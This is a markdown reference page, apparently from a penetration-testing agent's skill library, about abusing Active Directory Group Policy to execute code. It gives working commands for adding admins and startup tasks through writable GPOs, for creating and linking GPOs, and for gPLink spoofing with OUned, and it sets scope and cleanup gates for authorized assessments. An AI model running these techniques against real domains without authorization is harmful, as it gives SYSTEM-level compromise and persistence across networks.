# AD GPO Abuse — Writable GPOs, Linking & OU Scope to Code Execution

Scope/ROE and severity caveats: see `ad-methodology`. File-specific: every action
here writes to AD or to SYSVOL and executes on *other machines* the GPO links to —
blast radius is the GPO's linked scope, so confirm that scope explicitly and get the
go-ahead for anything beyond a reversible proof on an owned test OU. Discovery of
writable GPOs / `gPLink` rights is `references/recon-objects.md` § Group Policy Objects —
start there.

Exec/job paths for alias-only tools: `references/tooling.md` § Exec-safe tool invocations.
Windows-side tools (SharpGPOAbuse, pyGPOAbuse, StandIn, GroupPolicyBackdoor) are not in the
image: check `/opt/resources/windows/` and `command -v`; when absent, hand back the
prerequisite and use the native cmdlets below. OUned runs from the pod and is in the tool
manifest (`tool_request` id `ouned`).

## Prerequisites (which right, over what)

| Right | On | Gives |
|---|---|---|
| `GenericAll`/`GenericWrite`/`WriteDACL`/`WriteProperty`/`WriteOwner` | a GPO object | Edit its settings (GPC) or its ACL |
| Creator of the GPO | — | implicit edit/delete rights on it |
| `CreateChild` under `CN=Policies,CN=System,<domain>` (GPO-creation right) + "Manage Group Policy Links" (`WriteProperty` on `gPLink` of the OU) | the Policies container + an OU | Create your own GPO and link it to that OU (scope = that OU's computers/users) — OU rights alone do not grant GPO creation |
| `WriteProperty` on `gPLink` of an existing OU | OU | Point an existing link at a fake GPC served by an LDAP server you run (gPLink spoofing) — no GPO object is created |

Check with `Get-DomainObjectAcl -Identity <GPO> -ResolveGUIDs` (PowerView) /
`dacledit.py -action read …` (Impacket) / BloodHound `Owns`/`GenericWrite` edges on
`GPO` nodes.

## What a GPO can push (the payload shapes)

- **Immediate scheduled task** (`Machine\Preferences\ScheduledTasks`) or
  **startup/shutdown script** (`Machine\Scripts\Startup`) — runs as SYSTEM on every
  linked computer at next refresh.
- **Restricted Groups** — add a principal to local Administrators.
- **Registry/policy settings**, software installation (MSI), scripts as user.
- GPO refresh: ~90–120 min cycle domain-wide; `gpupdate /force` on a machine forces
  it locally (use one owned test machine for the proof).

## Abuse paths

### 1. Modify an existing writable GPO

```powershell
# Native (RSAT GroupPolicy module) — add a startup script to the GPO's SYSVOL dir:
$gpo = Get-GPO -Name '<GPO>'; $dir = "\\$env:USERDOMAIN\SYSVOL\$env:USERDOMAIN\Policies\{$($gpo.Id)}\Machine\Scripts\Startup"
# place script + Scripts.ini, or edit Machine\Preferences\ScheduledTasks\ScheduledTasks.xml directly
```
```bash
# Tooling (Windows foothold; /opt/resources/windows or operator-provisioned):
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <you> --GPOName '<GPO>'
/opt/tools/pyGPOAbuse/venv/bin/python3 /opt/tools/pyGPOAbuse/pygpoabuse.py $DOMAIN/$USER:$PASS -gpo '<GPO>' -command '…'
StandIn.exe --gpo '<GPO>' …            # .NET, more task/registry primitives
```
Revert: restore the SYSVOL file(s) you changed from the copy you took first
(`record_cleanup`), or remove the added principal/task — verify on a linked machine.

### 2. Create + link your own GPO (reversible owned-GPO proof)

Preferred proof shape: everything under a name you register, linked only to an OU
you control (a test OU with one test computer), then unlinked and deleted:

```powershell
$name = 'Assessment-<id>'                       # record_fixture before creating (state-change gate)
New-GPO -Name $name | New-GPLink -Target 'OU=AssessmentTest,DC=lab,DC=local' -LinkEnabled Yes
# add a startup script or immediate task scoped to that OU only, then:
gpupdate /force                                 # on the one test machine
# verify effect on the test machine, then cleanup:
Remove-GPLink -Name $name -Target 'OU=AssessmentTest,DC=lab,DC=local'
Remove-GPO -Name $name                          # deletes the SYSVOL Policies\{GUID} dir too
```
Link/scope facts to record for the finding: which OUs/sites the GPO is linked to
(`Get-GPLink -All` / `gPLink` attribute), its security filtering (which principals
it applies to), WMI filter, and whether `gpupdate` was forced.

### 3. gPLink spoofing (no GPO write needed — only link rights on the OU)

Point the OU's `gPLink` at a fake GPC that an LDAP server you run serves (OUned
bundles its own), with the GPT on an SMB share. The link names the fake GPC by a
DN whose domain components point at a host you run; no GPO object is created in
AD:

`[LDAP://cn={<GUID>},cn=policies,cn=system,DC=<machine>,DC=<domain>,DC=<tld>;0]`

Add a DNS A record for `<machine>.<domain>.<tld>` pointing at that server, and a
machine account with SPN `ldap/<machine>.<domain>.<tld>` whose key the LDAP server
holds. The policy client logs on with Kerberos on 389. The GPT comes from the SMB
share the fake GPC's `gPCFileSysPath` names, and the GPC and `GPT.INI` version
numbers must agree. Name a host in the link: one that names an IP address (with
or without a port) may be ignored. Computer policy applies to the computers under the OU and runs
its task as SYSTEM; user policy applies to the users under the OU on whatever
machine they log on to and runs as that user, so the logon decides the host.

Prerequisites: write on the OU's `gPLink`; a machine account with
an LDAP SPN (OUned's `ouned-addcomputer` creates one; a compromised machine
account can add its own); a machine account with a HOST SPN for the SMB server
(which can be the same account); and the DNS record to the machine running the
tool (on an already compromised machine, reverse port-forward 389 and 445 instead).

```bash
# In the tool manifest: tool_request(tool="ouned", reason="…"); command on PATH
ouned --config ouned.ini
```
`ouned.ini` holds the OU DN, domain/DC, the `gPLink`-writer account, the `[LDAP]`
machine account and key, `[SMB]` `smb-mode=domain` with a share of a host you
already control (the GPT is copied there), and the command type (computer or
user). Book 389 with `listener_request(port=389)`, and 445 too when
`smb-mode=embedded`; `smb-mode=domain` needs no 445 on the pod
(`references/relay-lateral-movement.md` § Listener Ports). Register every object
you create with `record_fixture` beforehand; OUned restores the original `gPLink` on
exit (a crash leaves a cleaning directory for `--clean <dir>`), and
`record_cleanup` closes the rest.

## GPO persistence

A GPO you control is itself a persistence primitive (startup script / scheduled
task re-runs on every refresh) — that half belongs to `references/persistence-misc.md` § GPO-Based Persistence
(standing persistence needs the sign-off list in `skill_load('ad-methodology')` § Actions Requiring Explicit Client Sign-Off).

## Next steps

- Finding the write rights / gPLink scope → `references/recon-objects.md` § Group Policy Objects
- Code execution on linked machines → credential harvest per
  `skill_ref('windows-host-methodology', 'windows-discovery')`, lateral movement per
  `references/relay-host-to-host.md`
- GPO-shaped persistence → `references/persistence-misc.md` § GPO-Based Persistence
